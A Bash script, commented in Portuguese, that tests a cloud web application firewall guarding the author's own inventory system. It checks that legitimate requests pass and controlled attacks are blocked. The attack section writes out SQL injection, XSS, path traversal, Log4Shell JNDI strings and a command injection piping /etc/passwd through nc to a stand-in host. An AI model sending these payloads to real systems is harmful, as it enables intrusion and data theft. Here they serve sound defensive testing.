#!/usr/bin/env bash
# Testa o WAF da OCI pelo Load Balancer, SEM mexer no DNS (curl --resolve). Rode na sua maquina (Git Bash/WSL/Linux):
#
#   infra/scripts/waf-test.sh <ip-publico-do-lb> <detection|block> [legit|attack|all] [--rate]
#
# O que faz:
#   legit  - requisicoes que o sistema faz de verdade (login por senha, token Google, planilha CSV, observacao,
#            exportacao, preflight CORS, health, webhook do Portainer com token falso). NENHUMA pode ser bloqueada.
#            Mandam so dados de teste e sem credencial: o backend responde 401 e nada e gravado.
#   attack - ataques controlados (SQL injection, XSS, path traversal, execucao de comandos, Log4Shell, scanner,
#            metodo invalido) contra o nosso proprio sistema. Em "block" cada um precisa ser bloqueado;
#            em "detection" nenhum pode ser (so e registrado no log do WAF).
#   --rate - alem disso, envia ~2000 requisicoes em ~1 minuto (limite do WAF por IP: 1800/min). E um teste de
#            carga leve: use so com o consentimento de quem opera, e espere 1 minuto antes de repetir.
#
# O bloqueio do WAF e reconhecido pelo CORPO {"error":"blocked"} (e pelo corpo "Too many requests" do limite), nao so pelo 403: o Spring
# Security tambem pode devolver 403 e nao deve ser confundido com o WAF.
#
# Variaveis opcionais (para testes automatizados): WAF_TEST_SCHEME (padrao https), WAF_TEST_PORT (padrao 443).
# Saida: uma linha por teste e codigo de saida 1 se algum resultado nao for o esperado.
set -euo pipefail

lb_ip="${1:-}"
mode="${2:-}"
scope="${3:-all}"
rate=0
for arg in "$@"; do [ "$arg" = "--rate" ] && rate=1; done
[ "$scope" = "--rate" ] && scope="all"
usage="uso: $0 <ip-publico-do-lb> <detection|block> [legit|attack|all] [--rate]"
[ -n "$lb_ip" ] && [ -n "$mode" ] || { echo "$usage" >&2; exit 1; }
case "$mode" in detection | block) ;; *) echo "$usage" >&2; exit 1 ;; esac
case "$scope" in legit | attack | all) ;; *) echo "$usage" >&2; exit 1 ;; esac
case "$lb_ip" in *[!0-9.]*) echo "ip invalido: $lb_ip" >&2; exit 1 ;; esac
command -v curl >/dev/null 2>&1 || { echo "curl nao encontrado." >&2; exit 1; }

scheme="${WAF_TEST_SCHEME:-https}"
port="${WAF_TEST_PORT:-443}"
front="inventariumifpe.me"
api="api.inventariumifpe.me"
portainer="portainer.inventariumifpe.me"
origin="https://${front}"

work="$(mktemp -d)"
trap 'rm -rf "$work"' EXIT
pass=0
fail=0

# request <host> <metodo> <caminho-com-query> [argumentos extras do curl...]
# Imprime "<status> <blocked|passed>": blocked = corpo do WAF ou 429 do limite de requisicoes.
request() {
  local host="$1" method="$2" path="$3"
  shift 3
  local body="$work/body" status
  # User-Agent padrao so quando o teste nao define o seu (dois cabecalhos deixariam o resultado ambiguo).
  local -a ua=(-H 'User-Agent: inventarium-waf-test')
  case "$*" in *"User-Agent:"*) ua=() ;; esac
  status="$(curl -sS -m 20 -o "$body" -w '%{http_code}' --path-as-is \
    --resolve "${host}:${port}:${lb_ip}" -X "$method" \
    "${ua[@]}" \
    "$@" "${scheme}://${host}:${port}${path}" 2>/dev/null || true)"
  [ -n "$status" ] || status="000"
  # Corpo estatico do WAF (waf.tf): bloqueio {"error":"blocked"} e limite "Too many requests". O 429 do Nginx
  # (login: "Too many attempts") NAO e do WAF e nao conta.
  if grep -q '"error":"blocked"' "$body" 2>/dev/null || grep -qx 'Too many requests' "$body" 2>/dev/null; then
    echo "$status blocked"
  else
    echo "$status passed"
  fi
}

report() {
  local ok="$1" name="$2" detail="$3"
  if [ "$ok" = "1" ]; then
    pass=$((pass + 1))
    printf 'OK    %-58s %s\n' "$name" "$detail"
  else
    fail=$((fail + 1))
    printf 'FALHA %-58s %s\n' "$name" "$detail"
  fi
}

# legit <nome> <host> <metodo> <caminho> [args curl...]  -> nunca pode ser bloqueado
legit() {
  local name="$1"
  shift
  local result
  result="$(request "$@")"
  case "$result" in
    "000 "*) report 0 "legit: $name" "sem resposta (LB inacessivel?)" ;;
    *" blocked") report 0 "legit: $name" "BLOQUEADO (falso positivo): HTTP ${result%% *}" ;;
    *) report 1 "legit: $name" "HTTP ${result%% *}" ;;
  esac
}

# attack <nome> <host> <metodo> <caminho> [args curl...]  -> em block deve ser bloqueado; em detection, nao
attack() {
  local name="$1"
  shift
  local result
  result="$(request "$@")"
  case "$result" in
    "000 "*) report 0 "attack: $name" "sem resposta (LB inacessivel?)" ;;
    *" blocked")
      if [ "$mode" = "block" ]; then report 1 "attack: $name" "bloqueado (HTTP ${result%% *})"; else report 0 "attack: $name" "bloqueado em detection (HTTP ${result%% *}): o WAF esta em block?"; fi
      ;;
    *)
      if [ "$mode" = "block" ]; then report 0 "attack: $name" "NAO bloqueado (HTTP ${result%% *})"; else report 1 "attack: $name" "passou como esperado em detection (HTTP ${result%% *}); confira o log do WAF"; fi
      ;;
  esac
}

# other_layer <nome> <host> <metodo> <caminho> [args curl...]  -> o WAF nao cobre (ele nao le o corpo JSON nem
# ve o TRACE como metodo invalido na pratica); outra camada (LB, Nginx, backend) precisa rejeitar com 4xx, em
# qualquer modo. Nao conta como bloqueio do WAF.
other_layer() {
  local name="$1"
  shift
  local result code
  result="$(request "$@")"
  code="${result%% *}"
  case "$code" in
    000) report 0 "outra camada: $name" "sem resposta (LB inacessivel?)" ;;
    4??) report 1 "outra camada: $name" "rejeitado fora do WAF (HTTP ${code})" ;;
    *) report 0 "outra camada: $name" "NAO rejeitado (HTTP ${code})" ;;
  esac
}

if [ "$scope" = "legit" ] || [ "$scope" = "all" ]; then
  echo "== Trafego legitimo (nunca pode ser bloqueado) - modo ${mode}"

  csv="planilha.csv"
  # Modelo real: BOM UTF-8, separador ";", acentos, valor em reais e observacao com aspas e virgula.
  # O arquivo fica no diretorio de trabalho e e citado por caminho RELATIVO no -F: o curl do Windows (Git Bash)
  # nao converte um "/tmp/..." dentro de "file=@...".
  pushd "$work" >/dev/null
  {
    printf '\xef\xbb\xbfC\xc3\xb3digo;Descri\xc3\xa7\xc3\xa3o;Respons\xc3\xa1vel;Valor;Sala;Observa\xc3\xa7\xc3\xb5es\n'
    printf '10234;Notebook Dell 14" i5;Jo\xc3\xa3o da Silva;3.450,00;Lab 02;"Tela trincada, trocar o cabo (ver chamado #45)"\n'
    printf '10235;Mesa em L - madeira;Maria D'"'"'Avila;890,50;Sala dos professores;Sem observacoes\n'
    printf '10236;Cadeira girat\xc3\xb3ria;Setor de TI;350,00;Almoxarifado;"Item com defeito; aguardando reparo"\n'
  } > "$csv"

  legit "front: pagina inicial" "$front" GET "/"
  legit "api: health" "$api" GET "/actuator/health"
  legit "api: preflight CORS do login" "$api" OPTIONS "/auth/login" \
    -H "Origin: ${origin}" -H 'Access-Control-Request-Method: POST' -H 'Access-Control-Request-Headers: content-type,authorization'
  legit "login por senha (usuario e senha comuns)" "$api" POST "/auth/login" \
    -H 'Content-Type: application/json' -d '{"username":"admin","password":"Senha-de-teste-123"}'
  legit "login por senha (senha com aspas, ponto e virgula e traco)" "$api" POST "/auth/login" \
    -H 'Content-Type: application/json' -d '{"username":"admin","password":"P@ss'"'"'w0rd\";--<x>#2026"}'
  legit "login Google (ID token JWT)" "$api" POST "/auth/google" \
    -H 'Content-Type: application/json' \
    -d '{"credential":"eyJhbGciOiJSUzI1NiIsImtpZCI6InRlc3RlIiwidHlwIjoiSldUIn0.eyJpc3MiOiJodHRwczovL2FjY291bnRzLmdvb2dsZS5jb20iLCJhdWQiOiJ0ZXN0ZSIsInN1YiI6IjEyMzQ1Njc4OSIsImVtYWlsIjoidGVzdGVAZXhlbXBsby5jb20iLCJleHAiOjE3NzAwMDAwMDB9.c2lnbmF0dXJlLWZhbHNhLXBhcmEtdGVzdGU"}'
  legit "dados do usuario (Bearer falso)" "$api" GET "/auth/me" -H 'Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.e30.ZmFsc28'
  legit "validar planilha CSV (multipart)" "$api" POST "/inventory/validate-sheet" \
    -H 'Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.e30.ZmFsc28' -F "file=@${csv};type=text/csv" -F 'inventoryId=1'
  legit "importar planilha CSV (multipart)" "$api" POST "/inventory/add-items" \
    -H 'Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.e30.ZmFsc28' -F "file=@${csv};type=text/csv" -F 'inventoryId=1'
  popd >/dev/null
  legit "observacao com aspas, traco e sinais" "$api" PATCH "/item/1/notes" \
    -H 'Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.e30.ZmFsc28' -H 'Content-Type: application/json' \
    -d '{"notes":"Item com defeito; trocar o '"'"'teclado'"'"' -- ver sala 2 (urgente) <prioridade alta> & conferir"}'
  legit "exportar planilha" "$api" GET "/item/export-sheet?inventoryId=1" -H 'Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.e30.ZmFsc28'
  legit "listar inventarios do usuario" "$api" GET "/inventory/user-inventories" -H 'Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.e30.ZmFsc28'
  legit "webhook do Portainer (token falso, nao faz deploy)" "$portainer" POST "/api/stacks/webhooks/00000000-0000-0000-0000-000000000000" \
    -H 'Content-Type: application/json' -d '{}'
  legit "grafana: pagina de login" "grafana.inventariumifpe.me" GET "/login"
fi

if [ "$scope" = "attack" ] || [ "$scope" = "all" ]; then
  echo "== Ataques controlados contra o nosso sistema - modo ${mode}"
  attack "SQL injection (UNION SELECT) na query" "$api" GET "/item/1?id=1%27%20UNION%20SELECT%20username%2Cpassword%20FROM%20users--%20-"
  attack "SQL injection (OR 1=1) no front" "$front" GET "/?q=%27%20OR%20%271%27%3D%271%27%3B%20DROP%20TABLE%20users%3B--"
  other_layer "SQL injection no corpo do login (JPA parametrizado, credencial invalida)" "$api" POST "/auth/login" \
    -H 'Content-Type: application/json' -d "{\"username\":\"admin' OR '1'='1' --\",\"password\":\"x' UNION SELECT NULL,NULL--\"}"
  attack "XSS (<script>) na query" "$front" GET "/?q=%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E"
  attack "XSS (onerror) na query" "$front" GET "/?q=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E"
  attack "path traversal (../../etc/passwd)" "$front" GET "/?file=../../../../etc/passwd"
  other_layer "path traversal no caminho (rejeitado pelo LB/Nginx)" "$api" GET "/..%2f..%2f..%2f..%2fetc%2fpasswd"
  attack "execucao de comandos (RCE) na query" "$api" GET "/item/1?cmd=%3B%20cat%20%2Fetc%2Fpasswd%20%7C%20nc%20192.0.2.1%204444"
  # Os ${jndi:...} abaixo sao literais de proposito (payload do ataque): nao devem ser expandidos.
  # shellcheck disable=SC2016
  attack "Log4Shell no User-Agent" "$front" GET "/" -H 'User-Agent: ${jndi:ldap://192.0.2.1:1389/a}'
  # shellcheck disable=SC2016
  attack "Log4Shell em cabecalho X-Api-Version" "$api" GET "/actuator/health" -H 'X-Api-Version: ${jndi:ldap://192.0.2.1:1389/a}'
  attack "scanner de vulnerabilidades (sqlmap)" "$front" GET "/" -H 'User-Agent: sqlmap/1.7.2#stable (https://sqlmap.org)'
  attack "scanner de vulnerabilidades (nikto)" "$front" GET "/" -H 'User-Agent: Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:Port Check)'
  other_layer "metodo TRACE (405 do backend)" "$front" TRACE "/"
  attack "metodo HTTP invalido (PROPFIND)" "$front" PROPFIND "/"
fi

if [ "$rate" = "1" ]; then
  echo "== Limite de requisicoes por IP (2000 requisicoes seguidas) - modo ${mode}"
  tally="$work/rate"
  # curl --parallel reaproveita conexoes e chega ao volume do limite (1800/min); um curl por requisicao nao chega.
  # O 429 do WAF tem corpo fixo de 17 bytes ("Too many requests"); o do Nginx (zona api) e uma pagina maior.
  started="$(date +%s)"
  curl -s -m 120 --parallel --parallel-max 50 --resolve "${front}:${port}:${lb_ip}"     -H "User-Agent: inventarium-waf-test" -o /dev/null -w '%{http_code} %{size_download}
'     "${scheme}://${front}:${port}/?n=[1-2000]" > "$tally" 2>/dev/null || true
  elapsed=$(($(date +%s) - started))
  [ "$elapsed" -gt 0 ] || elapsed=1
  total="$(grep -c . "$tally" || true)"
  limited="$(grep -c '^429 17$' "$tally" || true)"
  per_minute=$((total * 60 / elapsed))
  if [ "$limited" -gt 0 ] && [ "$mode" = "block" ]; then
    report 1 "rate: limite de 1800/min" "${limited} de ${total} receberam o 429 do WAF (${per_minute}/min)"
  elif [ "$limited" -gt 0 ]; then
    report 0 "rate: limite de 1800/min" "${limited} respostas 429 do WAF em detection"
  elif [ "$mode" = "detection" ]; then
    report 1 "rate: limite de 1800/min" "sem 429 do WAF em detection (${total} respostas)"
  elif [ "$per_minute" -lt 1800 ]; then
    # Nao e falha do WAF: a maquina de teste nao gerou volume para cruzar o limite.
    printf 'AVISO rate: inconclusivo, so alcancou %s req/min (limite 1800/min); rode de uma rede mais rapida
' "$per_minute"
  else
    report 0 "rate: limite de 1800/min" "nenhum 429 do WAF em ${total} requisicoes (${per_minute}/min)"
  fi
fi

echo
echo "Resultado: ${pass} ok, ${fail} falha(s) (modo ${mode})."
[ "$fail" -eq 0 ]
